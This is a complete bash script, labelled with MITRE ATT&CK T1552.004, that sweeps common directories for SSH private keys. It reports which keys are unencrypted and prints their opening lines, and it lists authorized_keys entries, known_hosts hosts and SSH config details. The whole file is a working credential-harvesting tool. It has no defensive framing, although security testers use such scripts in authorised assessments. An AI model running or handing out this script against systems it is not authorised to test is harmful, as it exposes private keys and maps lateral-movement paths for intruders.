#!/usr/bin/env bash
# ATT&CK: T1552.004 - Unsecured Credentials: Private Keys
set -euo pipefail

GREEN='\e[32m'; YELLOW='\e[33m'; RED='\e[31m'; RESET='\e[0m'

SEARCH_PATHS=(/home /root /var/www /opt /tmp /etc/ssh)
KEY_NAMES=(id_rsa id_dsa id_ecdsa id_ed25519 id_xmss '*.pem' '*.key')

usage() {
    cat >&2 <<EOF
Usage: $(basename "$0") [options]

Harvests SSH private keys, known_hosts, and authorized_keys across the filesystem.

Options:
  -p <path>   Search path (repeatable, replaces defaults)
  -q          Quiet — print file paths only, no content preview
  -h          Show this help

Examples:
  $(basename "$0")
  $(basename "$0") -p /home -p /var/www
  $(basename "$0") -q
EOF
    exit 1
}

CUSTOM_PATHS=()
QUIET=false

while getopts ":p:qh" opt; do
    case $opt in
        p) CUSTOM_PATHS+=("$OPTARG") ;;
        q) QUIET=true ;;
        h) usage ;;
        :) echo -e "${RED}[-] Option -$OPTARG requires an argument${RESET}" >&2; usage ;;
        \?) echo -e "${RED}[-] Unknown option: -$OPTARG${RESET}" >&2; usage ;;
    esac
done

[[ ${#CUSTOM_PATHS[@]} -gt 0 ]] && SEARCH_PATHS=("${CUSTOM_PATHS[@]}")

preview() {
    local file=$1
    [[ "$QUIET" == true ]] && return
    head -3 "$file" 2>/dev/null | sed 's/^/    /'
    echo "    [...]"
}

is_encrypted() {
    grep -q "ENCRYPTED\|Proc-Type.*ENCRYPTED" "$1" 2>/dev/null
}

echo -e "${YELLOW}[*] Harvesting SSH artifacts from: ${SEARCH_PATHS[*]}${RESET}"

# Private keys
echo -e "\n${RED}[!] Private keys:${RESET}"
for name_pattern in "${KEY_NAMES[@]}"; do
    while IFS= read -r key_file; do
        [[ -r "$key_file" ]] || continue
        grep -q "PRIVATE KEY" "$key_file" 2>/dev/null || continue

        if is_encrypted "$key_file"; then
            echo -e "${YELLOW}[~] $key_file (encrypted — needs passphrase)${RESET}"
        else
            echo -e "${RED}[!] $key_file (unencrypted)${RESET}"
        fi
        preview "$key_file"
    done < <(find "${SEARCH_PATHS[@]}" -name "$name_pattern" -type f 2>/dev/null)
done

# authorized_keys — shows what keys can log into this host
echo -e "\n${GREEN}[+] authorized_keys:${RESET}"
while IFS= read -r auth_file; do
    [[ -r "$auth_file" ]] || continue
    count=$(grep -c "ssh-" "$auth_file" 2>/dev/null || echo 0)
    echo -e "${GREEN}[+] $auth_file ($count entries)${RESET}"
    [[ "$QUIET" == false ]] && { grep "ssh-" "$auth_file" || true; } | cut -c1-100 | sed 's/^/    /'
done < <(find "${SEARCH_PATHS[@]}" -name "authorized_keys" -type f 2>/dev/null)

# known_hosts — reveals hosts this machine has connected to
echo -e "\n${GREEN}[+] known_hosts:${RESET}"
while IFS= read -r known_file; do
    [[ -r "$known_file" ]] || continue
    count=$(wc -l < "$known_file" 2>/dev/null || echo 0)
    echo -e "${GREEN}[+] $known_file ($count entries)${RESET}"
    if [[ "$QUIET" == false ]]; then
        if grep -q "^|" "$known_file"; then
            echo "    [hashed — use ssh-keygen -F <host> to query]"
        else
            head -5 "$known_file" | cut -d' ' -f1 | sed 's/^/    /'
        fi
    fi
done < <(find "${SEARCH_PATHS[@]}" -name "known_hosts" -type f 2>/dev/null)

# SSH config files — may reveal hosts, users, and key paths
echo -e "\n${YELLOW}[*] SSH config files:${RESET}"
while IFS= read -r conf_file; do
    [[ -r "$conf_file" ]] || continue
    echo -e "${GREEN}[+] $conf_file${RESET}"
    [[ "$QUIET" == false ]] && grep -iE "Host |User |IdentityFile|Port " "$conf_file" 2>/dev/null | sed 's/^/    /'
done < <(find "${SEARCH_PATHS[@]}" -name "config" -path "*/.ssh/*" -type f 2>/dev/null; \
         [[ -f /etc/ssh/sshd_config ]] && echo /etc/ssh/sshd_config)

echo -e "\n${YELLOW}[*] Done${RESET}"
